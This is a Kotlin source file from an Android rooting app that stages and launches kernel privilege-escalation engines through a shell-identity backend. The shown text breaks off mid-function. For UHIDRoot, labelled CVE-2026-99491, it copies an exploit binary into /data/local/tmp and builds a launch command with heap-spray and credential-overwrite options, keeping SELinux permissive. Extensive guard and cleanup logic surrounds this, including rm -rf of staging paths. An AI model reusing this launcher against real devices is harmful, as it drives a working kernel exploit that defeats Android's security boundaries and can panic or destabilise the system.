package com.dirtywrap.app.core

import android.content.Context
import android.os.SystemClock
import android.util.Base64
import com.dirtywrap.app.BuildConfig
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.NonCancellable
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.withContext
import org.json.JSONObject
import java.io.File

/**
 * 取 Root 引擎的准备器：只负责挑选并校验配置档、把引擎与配置档送到设备工作目录、拼出启动命令。
 * 执行与日志/会话状态由 MainViewModel 管理。
 *
 * 四个引擎都必须由 shell 身份（Shizuku / Shevery）启动，身份与 DirtyWrap 原版链路一致。
 */
object AcquireEngineRunner {
    private const val ENGINE_TMP_ROOT = "/data/local/tmp/dw_engine"
    private const val UHID_WORK = ENGINE_TMP_ROOT + "/uhidroot"
    private const val LS_HOME = ENGINE_TMP_ROOT + "/lspriv"
    private const val CHILLET_HOME = ENGINE_TMP_ROOT + "/chillet"
    private const val KSUP_HOME = ENGINE_TMP_ROOT + "/ksupreload"
    private const val MANAGER_PKG = "com.dirtywrap.app"
    internal const val UHID_PARK_FALLBACK = "/data/local/tmp/.dw_uhidroot_parked"
    internal const val KSUP_GUARD_FALLBACK = "/data/local/tmp/.dw_ksupreload_attempted"
    private const val LEGACY_UHID_WORK = "/data/local/tmp/cve99491"
    private val UHIDROOT_FAMILIES = setOf("6.6", "6.12", "6.18")
    private const val SHELL_UUID_REGEX =
        "^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\$"
    private val BOOT_ID_UUID_REGEX = Regex(SHELL_UUID_REGEX)
    internal fun isValidBootId(value: String): Boolean = BOOT_ID_UUID_REGEX.matches(value)
    private fun q(value: String): String = "'" + value.replace("'", "'\\''") + "'"

    /**
     * UHIDRoot 的 PARKED 防二次触发护栏：libdwuhid.so 一旦进入 armed 段（或 park_holder）就会在
     * workdir/PARKED 写入当前 boot_id 且同开机内不会删除，同开机再次运行会硬拒绝（防内核 panic）。
     * 暂存目录会被清理，所以把标记优先持久化到应用专属外部目录（卸载即删、重启后 boot_id 变化自然失效）；
     * 拿不到外部目录或 shell 身份写入失败时自动退回 /data/local/tmp/.dw_uhidroot_parked。
     */
    private fun uhidParkFile(ctx: Context): String {
        val dir = runCatching { ctx.getExternalFilesDir(null) }.getOrNull()
        if (dir != null) {
            runCatching { dir.mkdirs() }
            return dir.absolutePath + "/uhidroot-parked"
        }
        return UHID_PARK_FALLBACK
    }

    /** 把已有 PARKED 文件复制到 parkFile；先建父目录，shell 写外部目录失败时回退到 UHID_PARK_FALLBACK。 */
    private fun copyParkCmd(src: String, parkFile: String): String = buildString {
        val primary = parkFile.ifBlank { UHID_PARK_FALLBACK }
        val primaryDir = primary.substringBeforeLast('/', "")
        append("{ ")
        if (primaryDir.isNotEmpty()) append("mkdir -p ").append(q(primaryDir)).append(" && ")
        append("cp ").append(q(src)).append(' ').append(q(primary)).append("; } 2>/dev/null")
        if (primary != UHID_PARK_FALLBACK) {
            append(" || cp ").append(q(src)).append(' ').append(q(UHID_PARK_FALLBACK)).append(" 2>/dev/null")
        }
    }

    /**
     * 把当前合法 boot_id（读不到或非合法 UUID 时写非空占位符 unknown）写入 parkFile；
     * 写入失败时回退到 UHID_PARK_FALLBACK。统一小写规范化以便跨壳层与 Kotlin 侧一致比较。
     */
    private fun writeParkBootIdCmd(parkFile: String): String = buildString {
        val primary = parkFile.ifBlank { UHID_PARK_FALLBACK }
        val primaryDir = primary.substringBeforeLast('/', "")
        append("_dw_bid=\$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); ")
        append("printf '%s\\n' \"\$_dw_bid\" | grep -qE ").append(q(SHELL_UUID_REGEX)).append(" || _dw_bid=unknown; ")
        append("{ ")
        if (primaryDir.isNotEmpty()) append("mkdir -p ").append(q(primaryDir)).append(" && ")
        append("printf '%s\\n' \"\$_dw_bid\" > ").append(q(primary)).append("; } 2>/dev/null")
        if (primary != UHID_PARK_FALLBACK) {
            append(" || printf '%s\\n' \"\$_dw_bid\" > ").append(q(UHID_PARK_FALLBACK)).append(" 2>/dev/null")
        }
    }

    /**
     * POSIX shell 辅助函数片段：
     * - `_dw_is_uuid <val>`：校验标准 8-4-4-4-12 UUID；
     * - `_dw_is_preboot <path>`：通过 `now - /proc/uptime` 推算本次开机时间戳，
     *   仅当文件 mtime 与当前时间均为 2001 年后的合法墙钟且 mtime 早于本次开机 10s 以上时返回 0，
     *   用于让跨重启残留的 `unknown`/空文件/截断护栏自动过期解锁，同时避免本次开机内误删或 1970 时钟跳变误判。
     */
    private fun shellParkHelpers(): String = buildString {
        append("_dw_is_uuid() { printf '%s\\n' \"\$1\" | grep -qE ").append(q(SHELL_UUID_REGEX)).append("; }; ")
        append("_dw_boot_ts=''; ")
        append("_dw_now=\$(date +%s 2>/dev/null); case \"\$_dw_now\" in ''|*[!0-9]*) _dw_now='' ;; esac; ")
        append("_dw_up=\$(cat /proc/uptime 2>/dev/null); _dw_up=\${_dw_up%% *}; _dw_up=\${_dw_up%%.*}; ")
        append("case \"\$_dw_up\" in ''|*[!0-9]*) _dw_up='' ;; esac; ")
        append("if [ -n \"\$_dw_now\" ] && [ -n \"\$_dw_up\" ] && [ \"\$_dw_now\" -gt 1000000000 ] && [ \"\$_dw_now\" -gt \"\$_dw_up\" ]; then _dw_boot_ts=\$((_dw_now - _dw_up)); fi; ")
        append("_dw_is_preboot() { [ -n \"\$_dw_boot_ts\" ] || return 1; ")
        append("_mt=\$(stat -c %Y \"\$1\" 2>/dev/null || stat -f %m \"\$1\" 2>/dev/null); ")
        append("case \"\$_mt\" in ''|*[!0-9]*) return 1 ;; esac; ")
        append("[ \"\$_mt\" -gt 1000000000 ] && [ \"\$_mt\" -lt \$((_dw_boot_ts - 10)) ]; }; ")
    }

    /**
     * 清理共享目录里由四个引擎暂存/硬编码路径产生的全部临时物（含旧版本遗留）；
     * 删之前先安全抢救 UHIDRoot 的 PARKED 标记：
     * - 若源 PARKED 非普通文件、不可读、内容为空/非合法 UUID（如 unknown 或截断值）且不能证明早于本次开机，
     *   或抢救拷贝失败，保留对应目录不删除（fail-closed）；
     * - 仅当当前 boot_id 与源 PARKED 均为合法 UUID 且两者不等，或异常标记明确早于本次开机时，才判定为旧 boot 并清理。
     */
    internal fun stagingCleanupCmd(parkFile: String): String = buildString {
        val primary = parkFile.ifBlank { UHID_PARK_FALLBACK }
        append(shellParkHelpers())
        append("_dw_bid=\$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); ")
        append("_dw_park_has_cur() { _dw_is_uuid \"\$_dw_bid\" || return 1; ")
        append("for _f in ").append(q(primary))
        if (primary != UHID_PARK_FALLBACK) append(' ').append(q(UHID_PARK_FALLBACK))
        append("; do [ -f \"\$_f\" ] && [ -r \"\$_f\" ] && [ \"\$(cat \"\$_f\" 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f')\" = \"\$_dw_bid\" ] && return 0; done; return 1; }; ")
        append("_dw_rescue_dir() { _d=\"\$1\"; _p=\"\$_d/PARKED\"; ")
        append("if [ -e \"\$_p\" ]; then ")
        append("if [ ! -f \"\$_p\" ] || [ ! -r \"\$_p\" ]; then if _dw_is_preboot \"\$_p\"; then :; else return 1; fi; ")
        append("else _v=\$(cat \"\$_p\" 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f') || return 1; ")
        append("if ! _dw_is_uuid \"\$_v\"; then if _dw_is_preboot \"\$_p\"; then :; else return 1; fi; ")
        append("elif ! _dw_is_uuid \"\$_dw_bid\" || [ \"\$_v\" = \"\$_dw_bid\" ]; then ")
        append("if ! _dw_park_has_cur; then ")
        val primaryDir = primary.substringBeforeLast('/', "")
        append("{ ")
        if (primaryDir.isNotEmpty()) append("mkdir -p ").append(q(primaryDir)).append(" && ")
        append("cp \"\$_p\" ").append(q(primary)).append("; } 2>/dev/null")
        if (primary != UHID_PARK_FALLBACK) {
            append(" || cp \"\$_p\" ").append(q(UHID_PARK_FALLBACK)).append(" 2>/dev/null")
        }
        append(" || return 1; fi; fi; fi; fi; ")
        append("rm -rf \"\$_d\" 2>/dev/null; return 0; }; ")
        append("_dw_uok=0; _dw_rescue_dir ").append(q(UHID_WORK)).append(" && _dw_uok=1; ")
        append("_dw_rescue_dir ").append(q(LEGACY_UHID_WORK)).append(" || true; ")
        append("rm -rf ").append(q(CHILLET_HOME)).append(' ').append(q(LS_HOME)).append(' ').append(q(KSUP_HOME)).append(" 2>/dev/null; ")
        append("if [ \"\$_dw_uok\" = 1 ]; then rmdir ").append(q(ENGINE_TMP_ROOT)).append(" 2>/dev/null || rm -rf ").append(q(ENGINE_TMP_ROOT)).append(" 2>/dev/null; ")
        append("else rmdir ").append(q(ENGINE_TMP_ROOT)).append(" 2>/dev/null; fi; ")
        append("rm -rf /data/local/tmp/w /data/local/tmp/uhidroot-ksud.* /data/local/tmp/ksud.* /data/local/tmp/ksud 2>/dev/null; ")
        append("rm -f /data/local/tmp/ksu_stage.sh /data/local/tmp/timer_last.log /data/local/tmp/timer.log ")
        append("/data/local/tmp/timer-shell.log /data/local/tmp/timer.stage.pid /data/local/tmp/libksud.so ")
        append("/data/local/tmp/libdwksud.so 2>/dev/null; true")
    }

    /**
     * 日志目录放在应用专属外部目录 Android/data/<pkg>/files/engine-logs：卸载时跟随应用一起删除。
     * shell 身份写入失败时引擎脚本会自动退回 /data/local/tmp，并在退出时清理。
     */
    private fun engineLogDir(ctx: Context): String {
        val dir = runCatching { ctx.getExternalFilesDir("engine-logs") }.getOrNull() ?: return ""
        return runCatching {
            dir.mkdirs()
            if (dir.isDirectory && dir.canWrite()) dir.absolutePath else ""
        }.getOrDefault("")
    }

    /**
     * @return 可启动的引擎描述；配置档不匹配、资产缺失或暂存失败时记录原因并返回 null（不会盲跑）。
     */
    suspend fun prepare(
        ctx: Context,
        backend: ShellBackend,
        engine: AcquireEngine,
        log: (String, LogLevel) -> Unit,
    ): EngineLaunch? {
        if (engine == AcquireEngine.BUILTIN) return null
        if (!backend.ready()) {
            log("[${engine.label}] Shell 通道未就绪：引擎需要 Shizuku/Shevery 以 shell 身份启动", LogLevel.ERROR)
            return null
        }
        val local = runCatching { DeviceInspector.localSnapshot() }.getOrNull()
        if (local == null) {
            log("[${engine.label}] 无法读取本机内核信息", LogLevel.ERROR)
            return null
        }
        val release = local.kernel.release.trim()
        if (release.isEmpty()) {
            log("[${engine.label}] 读不到 uname -r，无法匹配内核配置档", LogLevel.ERROR)
            return null
        }
        log("[${engine.label}] 设备：${local.model} · Android ${local.release} (SDK ${local.sdk}) · 内核 $release · page=${local.pageSize}", LogLevel.INFO)
        val parkFile = uhidParkFile(ctx)
        val guardFile = ksupGuardFile(ctx)
        // UHIDRoot 必须在清理暂存目录之前先校验 PARKED 护栏（包含暂存与旧版目录里的 PARKED），
        // 避免清理阶段破坏 fail-closed；未通过时直接拒绝返回，不碰任何目录。
        if (engine == AcquireEngine.UHIDROOT) {
            val tag = AcquireEngine.UHIDROOT.label
            val family = release.split('-', '.').take(2).joinToString(".")
            if (family !in UHIDROOT_FAMILIES) {
                log("[$tag] 本机内核 $release 不在支持范围（仅 6.6 / 6.12 / 6.18）", LogLevel.ERROR)
                return null
            }
            val parkCheck = backend.exec(buildUhidParkCheckCmd(parkFile), 10_000L)
            when (evaluateUhidParkCheck(parkCheck)) {
                ParkVerdict.BLOCKED_PARKED -> {
                    log("[$tag] 本 boot 已存在 PARKED 护栏标记（UHIDRoot 已触发过或中途停止，可能仍有驻留 anchor/holder）：再次触发可能导致内核 panic，请重启手机后再试", LogLevel.ERROR)
                    return null
                }
                ParkVerdict.BLOCKED_CHECK_ERROR -> {
                    log("[$tag] 无法校验 PARKED 护栏状态（shell 超时或执行失败），为防内核 panic 已拒绝启动", LogLevel.ERROR)
                    return null
                }
                ParkVerdict.CLEAR -> Unit
            }
        }
        // KernelSU Preload 同开机只允许尝试一次：上游说明失败尝试可能残留污染内核状态、需重启后再试。
        // 护栏检查必须在清理暂存目录之前完成，且 shell 超时/异常/状态异常一律 fail-closed 拒绝启动。
        if (engine == AcquireEngine.KSUPRELOAD) {
            val tag = AcquireEngine.KSUPRELOAD.label
            val guardCheck = try {
                backend.exec(buildKsupGuardCheckCmd(guardFile), 10_000L)
            } catch (e: CancellationException) {
                throw e
            } catch (_: Throwable) {
                null
            }
            if (guardCheck == null) {
                log("[$tag] 无法校验本次开机尝试护栏（shell 执行异常），为防同开机重复触发已拒绝启动", LogLevel.ERROR)
                return null
            }
            when (evaluateKsupGuardCheck(guardCheck)) {
                KsupGuardVerdict.BLOCKED_ATTEMPTED -> {
                    log("[$tag] 本 boot 已尝试过该引擎（或护栏状态异常）：失败尝试可能残留污染内核状态，禁止同一开机内重复触发，请重启手机后再试", LogLevel.ERROR)
                    return null
                }
                KsupGuardVerdict.BLOCKED_CHECK_ERROR -> {
                    log("[$tag] 无法校验本次开机尝试护栏状态（shell 超时或执行失败），为防同开机重复触发已拒绝启动", LogLevel.ERROR)
                    return null
                }
                KsupGuardVerdict.CLEAR -> Unit
            }
        }
        // 引擎暂存目录只能放 /data/local/tmp（shell 身份要能执行，App 私有目录不可执行、外置存储 noexec）；
        // 每次准备前先清掉上一次遗留，退出时再由各引擎的 trap 删除本次暂存，准备中途失败也会立即回滚。
        // 注意：runCatching 放在 withContext(NonCancellable) 内部，避免吞掉退出作用域时抛出的 CancellationException。
        val cleaned = withContext(NonCancellable) {
            runCatching { backend.exec(stagingCleanupCmd(parkFile), 15_000L) }.getOrNull()
        }
        currentCoroutineContext().ensureActive()
        if (cleaned == null || cleaned.timedOut) {
            log("[${engine.label}] 清理上次暂存目录超时，继续尝试", LogLevel.WARN)
        }
        val nativeDir = ctx.applicationInfo.nativeLibraryDir
        val logDir = engineLogDir(ctx)
        val launch = try {
            when (engine) {
                AcquireEngine.BUILTIN -> null
                AcquireEngine.UHIDROOT -> prepareUhidroot(ctx, backend, nativeDir, release, logDir, parkFile, log)
                AcquireEngine.CHILLET -> prepareChillet(ctx, backend, nativeDir, local, release, logDir, log)
                AcquireEngine.LSPRIVILEGE -> prepareLsPrivilege(ctx, backend, nativeDir, release, logDir, log)
                AcquireEngine.KSUPRELOAD -> prepareKsupreload(ctx, backend, nativeDir, local, logDir, guardFile, log)
            }
        } catch (e: CancellationException) {
            cleanupStaging(ctx, backend)
            throw e
        } catch (t: Throwable) {
            log("[${engine.label}] 准备引擎异常：${t.javaClass.simpleName} ${t.message ?: ""}".trim(), LogLevel.ERROR)
            null
        }
        // 准备失败（配置档校验中途失败、资源缺失、写入/复制失败或异常）：立即清掉已经写进共享目录的半成品。
        if (launch == null) cleanupStaging(ctx, backend)
        return launch
    }

    /**
     * 清理四个引擎在共享目录留下的暂存与硬编码临时文件。
     * 供准备失败回滚，以及「准备成功但进程没能启动/启动前被停止」时由调用方兜底调用。
     */
    suspend fun cleanupStaging(ctx: Context, backend: ShellBackend) {
        val parkFile = runCatching { uhidParkFile(ctx) }.getOrDefault(UHID_PARK_FALLBACK)
        withContext(NonCancellable) {
            runCatching { backend.exec(stagingCleanupCmd(parkFile), 15_000L) }
        }
    }

    internal enum class ParkVerdict { CLEAR, BLOCKED_PARKED, BLOCKED_CHECK_ERROR }

    /** 仅检查本应用外部目录是否存在未过期（或待复核）的 UHIDRoot PARKED 文件，供离线时决定是否放行打开恢复弹层。 */
    internal fun hasLocalUhidParkFile(ctx: Context): Boolean {
        val parkFile = runCatching { uhidParkFile(ctx) }.getOrDefault(UHID_PARK_FALLBACK)
        if (parkFile == UHID_PARK_FALLBACK) return false
        return runCatching { File(parkFile).exists() }.getOrDefault(false)
    }

    private fun isLocalFilePreboot(file: File): Boolean {
        val mtimeSec = file.lastModified() / 1000L
        val nowSec = System.currentTimeMillis() / 1000L
        val upSec = runCatching { SystemClock.elapsedRealtime() / 1000L }.getOrDefault(-1L)
        if (mtimeSec <= 1_000_000_000L || nowSec <= 1_000_000_000L || upSec < 0L || nowSec <= upSec) {
            return false
        }
        val bootTs = nowSec - upSec
        return mtimeSec < bootTs - 10L
    }

    /**
     * 供「恢复系统状态」探测当前开机是否存在 UHIDRoot PARKED 护栏：
     * - Shell 通道就绪时通过 shell 一次检查外部目录、回退路径、暂存目录与旧目录；
     * - Shell 通道未就绪时在本地只读检查外部目录的护栏文件与 /proc/sys/kernel/random/boot_id。
     */
    internal suspend fun checkUhidParkState(ctx: Context, backend: ShellBackend, shellReady: Boolean): ParkVerdict {
        val parkFile = runCatching { uhidParkFile(ctx) }.getOrDefault(UHID_PARK_FALLBACK)
        if (shellReady) {
            val res = try {
                backend.exec(buildUhidParkCheckCmd(parkFile), 10_000L)
            } catch (e: CancellationException) {
                throw e
            } catch (_: Throwable) {
                return ParkVerdict.BLOCKED_CHECK_ERROR
            }
            return evaluateUhidParkCheck(res)
        }
        // 无 Shell 时若连外部目录也不可用（退回 /data/local/tmp 回退路径），App 沙箱无法可靠探测，按 fail-closed 返回检查失败。
        if (parkFile == UHID_PARK_FALLBACK) return ParkVerdict.BLOCKED_CHECK_ERROR
        val f = File(parkFile)
        if (!f.exists()) return ParkVerdict.CLEAR
        if (!f.isFile || !f.canRead()) {
            if (isLocalFilePreboot(f)) {
                runCatching { f.delete() }
                return ParkVerdict.CLEAR
            }
            return ParkVerdict.BLOCKED_PARKED
        }
        val saved = runCatching { f.readText().trim() }.getOrElse { return ParkVerdict.BLOCKED_PARKED }
        // 只有「合法 UUID 且明确不等于当前合法 boot_id」或「异常标记 mtime 明确早于本次开机」才允许清理并判 CLEAR。
        if (!isValidBootId(saved)) {
            if (isLocalFilePreboot(f)) {
                runCatching { f.delete() }
                return ParkVerdict.CLEAR
            }
            return ParkVerdict.BLOCKED_PARKED
        }
        val bootId = runCatching { File("/proc/sys/kernel/random/boot_id").readText().trim() }.getOrDefault("")
        if (!isValidBootId(bootId)) return ParkVerdict.BLOCKED_PARKED
        if (saved.equals(bootId, ignoreCase = true)) return ParkVerdict.BLOCKED_PARKED
        runCatching { f.delete() }
        return ParkVerdict.CLEAR
    }

    internal fun buildUhidParkCheckCmd(parkFile: String): String = buildString {
        val candidates = linkedSetOf<String>()
        if (parkFile.isNotBlank()) candidates.add(parkFile)
        candidates.add(UHID_PARK_FALLBACK)
        candidates.add("$UHID_WORK/PARKED")
        candidates.add("$LEGACY_UHID_WORK/PARKED")
        append(shellParkHelpers())
        append("bid=\$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); ")
        append("printf 'BOOT=%s\\n' \"\$bid\"; ")
        append("for pf in")
        for (p in candidates) append(' ').append(q(p))
        append("; do ")
        append("if [ -e \"\$pf\" ]; then ")
        append("if [ ! -f \"\$pf\" ] || [ ! -r \"\$pf\" ]; then ")
        append("if _dw_is_preboot \"\$pf\"; then rm -rf \"\$pf\" 2>/dev/null; else printf 'UNREADABLE=%s\\n' \"\$pf\"; fi; ")
        append("else val=\$(cat \"\$pf\" 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); ")
        append("if [ -z \"\$val\" ]; then ")
        append("if _dw_is_preboot \"\$pf\"; then rm -f \"\$pf\" 2>/dev/null; else printf 'EMPTY=%s\\n' \"\$pf\"; fi; ")
        append("elif ! _dw_is_uuid \"\$val\"; then ")
        append("if _dw_is_preboot \"\$pf\"; then rm -f \"\$pf\" 2>/dev/null; else printf 'INVALID=%s\\n' \"\$pf\"; fi; ")
        append("else printf 'PARK=%s\\n' \"\$val\"; ")
        // 仅当当前 boot_id 与护栏内容均为合法 UUID 且两者不等（已跨重启）时才清理过期护栏文件。
        append("if _dw_is_uuid \"\$bid\" && [ \"\$val\" != \"\$bid\" ]; then rm -f \"\$pf\" 2>/dev/null; fi; ")
        append("fi; fi; fi; done")
    }

    internal fun evaluateUhidParkCheck(result: ShellResult): ParkVerdict {
        if (result.timedOut || result.exitCode != 0) return ParkVerdict.BLOCKED_CHECK_ERROR
        var bootId = ""
        val parkValues = ArrayList<String>()
        var hasSuspicious = false
        for (rawLine in result.stdout.lineSequence()) {
            val line = rawLine.trimEnd('\r')
            when {
                line.startsWith("BOOT=") -> bootId = line.substring(5).trim()
                line.startsWith("UNREADABLE=") || line.startsWith("EMPTY=") || line.startsWith("INVALID=") ->
                    hasSuspicious = true
                line.startsWith("PARK=") -> {
                    val v = line.substring(5).trim()
                    if (!isValidBootId(v)) hasSuspicious = true else parkValues.add(v)
                }
            }
        }
        if (hasSuspicious) return ParkVerdict.BLOCKED_PARKED
        if (parkValues.isEmpty()) return ParkVerdict.CLEAR
        if (!isValidBootId(bootId)) return ParkVerdict.BLOCKED_PARKED
        if (parkValues.any { it.equals(bootId, ignoreCase = true) }) {
            return ParkVerdict.BLOCKED_PARKED
        }
        return ParkVerdict.CLEAR
    }

    // ───────────────────────── UHIDRoot (CVE-2026-99491) ─────────────────────────

    private suspend fun prepareUhidroot(
        ctx: Context,
        backend: ShellBackend,
        nativeDir: String,
        release: String,
        logDir: String,
        parkFile: String,
        log: (String, LogLevel) -> Unit,
    ): EngineLaunch? {
        val tag = AcquireEngine.UHIDROOT.label
        val uptimeSec = SystemClock.elapsedRealtime() / 1000L
        if (uptimeSec < 90L) {
            log("[$tag] 开机仅 ${uptimeSec}s：内存尚未充分碎片化，请等开机满 3 分钟后再试", LogLevel.ERROR)
            return null
        }
        if (uptimeSec < 180L) log("[$tag] 开机仅 ${uptimeSec}s：建议等开机满 3 分钟后再试（当前仍继续）", LogLevel.WARN)

        // 配置档必须满足：index 里的 release == 本机 uname -r，且 profile JSON 内的 release 也一致。
        val indexText = runCatching { readAsset(ctx, "engines/uhidroot/profiles/index.json") }.getOrNull()
        if (indexText == null) {
            log("[$tag] 资产缺少 profiles/index.json", LogLevel.ERROR)
            return null
        }
        val entry = runCatching {
            val profiles = JSONObject(indexText).optJSONArray("profiles") ?: return@runCatching null
            (0 until profiles.length()).asSequence()
                .map { profiles.optJSONObject(it) }
                .firstOrNull { it?.optString("release") == release }
        }.getOrNull()
        if (entry == null) {
            log("[$tag] 没有与本机内核完全匹配的配置档（$release）", LogLevel.ERROR)
            return null
        }
        val file = entry.optString("file")
        if (file.isEmpty() || file.contains("..")) {
            log("[$tag] index 中配置档路径非法：$file", LogLevel.ERROR)
            return null
        }
        val profileText = runCatching { readAsset(ctx, "engines/uhidroot/$file") }.getOrNull()
        val profileRelease = profileText?.let { runCatching { JSONObject(it).optString("release") }.getOrNull() }
        if (profileText == null || profileRelease != release) {
            log("[$tag] 配置档内容与内核不匹配或缺失（$file）", LogLevel.ERROR)
            return null
        }
        log("[$tag] 配置档命中：$file（${entry.optString("source")}）", LogLevel.INFO)

        // 每次准备前 prepare() 已清理过旧暂存与 uhidroot-ksud.*/ksud.*，这里只需写入本次文件：
        // 先写文本资产（profile.json / late-load.sh 会创建目录），再复制二进制，避免目录不存在导致 cp 失败；
        // 顺序不能反——启动脚本会校验 late-load.sh 可读，若写完后再 rm 会使引擎必然失败。
        val nativeTool = "$nativeDir/libdwuhid.so"
        val okProfile = writeRemoteText(backend, "$UHID_WORK/profile.json", profileText, "644")
        if (!okProfile) {
            log("[$tag] 暂存配置档失败（$UHID_WORK/profile.json）", LogLevel.ERROR)
            return null
        }
        val lateLoad = runCatching { readAsset(ctx, "engines/uhidroot/late-load.sh") }.getOrNull()
        if (lateLoad == null) {
            log("[$tag] 资产缺少 engines/uhidroot/late-load.sh", LogLevel.ERROR)
            return null
        }
        val okLateLoad = writeRemoteText(backend, "$UHID_WORK/late-load.sh", lateLoad, "755")
        if (!okLateLoad) {
            log("[$tag] 暂存 late-load.sh 失败（$UHID_WORK/late-load.sh）", LogLevel.ERROR)
            return null
        }
        val stageCmd = buildString {
            append("cp ").append(q(nativeTool)).append(' ').append(q("$UHID_WORK/tool")).append(" && chmod 755 ").append(q("$UHID_WORK/tool"))
        }
        val rStage = backend.exec(stageCmd, 20_000L)
        if (rStage.timedOut || rStage.exitCode != 0) {
            log("[$tag] 复制引擎二进制失败：${rStage.stderr.trim().take(200)}".trim(), LogLevel.ERROR)
            return null
        }
        return EngineLaunch(
            engine = AcquireEngine.UHIDROOT,
            command = buildUhidrootCommand(logDir, parkFile),
            successExitCodes = setOf(0, 4),
        )
    }

    /**
     * 与参考实现 Cve99491Command 的非安全模式、不软重启分支逐段一致：
     * 保留 tool 真实退出码；SELinux 自检未通过 / 驻留进程 / 模块未加载 / su 未就绪 → exit 4（根已拿到）。
     * 管理器固定为 com.dirtywrap.app（与 DirtyWrap 的 libdwksud.so / --package-name 约定配套）。
     */
    internal fun buildUhidrootCommand(logDir: String, parkFile: String): String {
        val w = UHID_WORK
        val sb = StringBuilder(2048)
        // 清理函数（防重入）：
        // 1) 拷贝 $w/PARKED 前先校验合法 UUID；若内容为空/截断/非 UUID 或 tool 仍在后台跑，写入当前 boot_id（读不到写 unknown）；
        // 2) 若后台 tool 仍在运行（如用户点击停止），只持久化护栏与当前日志、杀掉 sleep/watchdog，绝不抽走 $w 与运行时脚本/临时 ksud；
        // 3) 仅清理本引擎子目录 $w（外加 rmdir 尝试清父目录），绝不误删其他引擎目录。
        sb.append("_dw_clean() { if [ -n \"\$_DW_CLEANED\" ]; then return 0; fi; _DW_CLEANED=1; _dw_keep_uhid=0; _dw_bg_alive=0; ")
        sb.append("if [ -n \"\$tp\" ] && kill -0 \"\$tp\" 2>/dev/null; then _dw_bg_alive=1; fi; ")
        sb.append("_dw_pv=''; if [ -f ").append(q("$w/PARKED")).append(" ] && [ -r ").append(q("$w/PARKED"))
            .append(" ]; then _dw_pv=\$(cat ").append(q("$w/PARKED")).append(" 2>/dev/null | tr -d ' \\t\\r\\n' | tr 'A-F' 'a-f'); fi; ")
        sb.append("if printf '%s\\n' \"\$_dw_pv\" | grep -qE ").append(q(SHELL_UUID_REGEX)).append("; then ")
            .append(copyParkCmd("$w/PARKED", parkFile)).append(" || _dw_keep_uhid=1; ")
        sb.append("elif [ -e ").append(q("$w/PARKED")).append(" ] || [ \"\$_dw_bg_alive\" = 1 ]; then ")
            .append(writeParkBootIdCmd(parkFile)).append(" || _dw_keep_uhid=1; fi; ")
        if (logDir.isNotEmpty()) {
            sb.append("if [ -d ").append(q(logDir)).append(" ]; then cp ").append(q("$w/tool.log")).append(' ')
                .append(q("$w/late-load.txt")).append(' ').append(q("$logDir/")).append(" 2>/dev/null; fi; ")
        }
        sb.append("[ -n \"\$_sp\" ] && kill \"\$_sp\" 2>/dev/null; ")
        sb.append("wp=\$(cat ").append(q("$w/watchdog.pid")).append(" 2>/dev/null); ")
        sb.append("case \"\$wp\" in ''|0|*[!0-9]*) ;; *) kill \"\$wp\" 2>/dev/null ;; esac; ")
        sb.append("if [ \"\$_dw_bg_alive\" = 0 ]; then ")
        sb.append("if [ \"\$_dw_keep_uhid\" = 0 ]; then rm -rf ").append(q(w)).append(" 2>/dev/null; rmdir ").append(q(ENGINE_TMP_ROOT)).append(" 2>/dev/null; fi; ")
        sb.append("rm -rf /data/local/tmp/uhidroot-ksud.* /data/local/tmp/ksud.* 2>/dev/null; fi; }; ")
        // EXIT 只在正常退出/显式 exit 时触发；停止按钮发 SIGTERM/INT、断开时 SIGHUP 需要单独 trap。
        sb.append("trap _dw_clean 0; trap '_dw_clean; exit 130' INT; trap '_dw_clean; exit 143' TERM; trap '_dw_clean; exit 129' HUP; ")
        sb.append("mkdir -p ").append(q(w)).append(" || { echo \"[fail] mkdir\"; exit 1; }; ")
        sb.append("chmod 755 ").append(q("$w/tool")).append(' ').append(q("$w/late-load.sh")).append("; ")
        sb.append("[ -x ").append(q("$w/tool")).append(" ] && [ -r ").append(q("$w/profile.json"))
            .append(" ] && [ -r ").append(q("$w/late-load.sh")).append(" ] || { echo \"[fail] stage files missing or unreadable\"; exit 1; }; ")
        sb.append("cd ").append(q(w)).append(" || { echo \"[fail] cd\"; exit 1; }; ")
        sb.append("{ echo \"CVE99491 run-start\" > /dev/kmsg; } 2>/dev/null; ")
        sb.append("( n=0; while [ \$n -lt 40 ]; do sleep 3; n=\$((n+3)); echo \"CVE99491 alive \${n}s\" > /dev/kmsg 2>/dev/null; done ) >/dev/null 2>&1 & ")
        sb.append("echo \$! > ").append(q("$w/watchdog.pid")).append("; ")
        sb.append("CVE99491_SPRAY_UDP=1 CVE99491_KEEP_PERMISSIVE=1 MGR_PKG=").append(q(MANAGER_PKG))
        sb.append(" CVE99491_RUNMETA=\"ver=${BuildConfig.VERSION_NAME}(${BuildConfig.VERSION_CODE}) prof=\$(sha256sum profile.json 2>/dev/null | cut -c1-8)\"")
        val inner = "OUT=" + q("$w/late-load.txt") + " sh " + w + "/late-load.sh"
        sb.append(" CVE99491_SHELL_CMD=").append(q(inner))
        // 后台启动 + wait：POSIX/mksh 的 wait 会被 SIGTERM 立即打断并执行 trap（前台同步等待会推迟到子进程退出，
        // 而 ShizukuRemoteProcess 的 destroy()/destroyForcibly() 只发 SIGTERM，前台阻塞时停止会一直等子进程结束）；
        // 合并 2>&1 避免后台 tool 独立占住 Shizuku 未缓存的 errorStream；wait 返回后清空 tp。
        sb.append(" ./tool --mode=real_cred --force-fire --spray 4096 --spread 4096 300 --profile ./profile.json --workdir ").append(q(w))
        sb.append(" 2>&1 & tp=\$!; wait \"\$tp\"; rc=\$?; tp=''; echo \"[done] tool rc=\$rc\"; ")
        sb.append("wp=\$(cat ").append(q("$w/watchdog.pid")).append(" 2>/dev/null); ")
